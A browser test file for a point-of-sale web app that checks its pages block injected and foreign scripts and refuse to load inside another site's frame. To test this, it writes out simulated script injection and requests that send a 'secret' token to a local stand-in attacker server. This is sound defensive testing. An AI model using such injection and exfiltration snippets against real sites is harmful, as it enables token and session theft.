"""F78: a page of the till runs only its own code and never sits inside another site.

A foreign script on these pages could read the sign-in and take payments as that person, and a
page hidden in a frame could collect taps meant for something else. The browser stops both, if told to."""

import http.server
import threading

import pytest
from playwright.sync_api import expect

INJECT = """() => {
  window.stolen = [];
  const s = document.createElement('script'); s.textContent = "window.stolen.push('inline')"; document.body.append(s);
  const b = document.createElement('button'); b.setAttribute('onclick', "window.stolen.push('handler')");
  document.body.append(b); b.click(); b.remove();
}"""


@pytest.fixture
def stranger():
    """Another site: serves a script and a picture, and shows the till in a frame."""
    asked = []

    class Site(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            asked.append(self.path)
            kind, body = "text/javascript", b"window.stolen.push('foreign')"
            if self.path.startswith("/frame?"):
                kind, body = "text/html", f'<iframe src="{self.path[7:]}"></iframe>'.encode()
            self.send_response(200)
            self.send_header("Content-Type", kind)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_port}", asked
    srv.shutdown()
    srv.server_close()


@pytest.mark.parametrize("path", ["/one/", "/office/", "/setup/", "/classic"])
def test_foreign_code_does_not_run_and_nothing_is_sent_out(browser, server, stranger, path):
    site, asked = stranger
    page = browser.new_context().new_page()
    page.goto(server.base + path)
    page.evaluate(INJECT)
    page.evaluate("""async (site) => {
      const done = (e) => new Promise((r) => { e.onload = e.onerror = r; document.body.append(e); });
      const s = document.createElement('script'); s.src = site + '/evil.js';
      const i = document.createElement('img'); i.src = site + '/picture?token=secret';
      await Promise.all([done(s), done(i), fetch(site + '/fetch?token=secret').catch(() => null)]);
    }""", site)
    assert page.evaluate("window.stolen") == []
    assert asked == []


@pytest.mark.parametrize("path", ["/one/", "/office/", "/setup/", "/classic"])
def test_the_page_does_not_open_inside_another_site(browser, server, stranger, path):
    site, _ = stranger
    page = browser.new_context().new_page()
    page.goto(f"{site}/frame?{server.base}{path}")
    inner = page.frames[1]
    assert inner.locator("header, main, #app, form").count() == 0, inner.url


def test_the_old_demo_till_still_sells(browser, server):
    """Its script and style live in the page itself, so they are allowed by their exact content."""
    page = browser.new_context().new_page()
    blocked = []
    page.on("console", lambda m: blocked.append(m.text) if m.type == "error" else None)
    page.goto(f"{server.base}/classic")
    page.click("#drawer button")
    page.locator("#products button").first.click()
    page.fill("#tendered", "100,00")
    page.click("#pay")
    expect(page.locator("#receipt")).to_be_visible()
    assert page.evaluate("getComputedStyle(document.querySelector('main')).display") == "grid"
    assert blocked == []
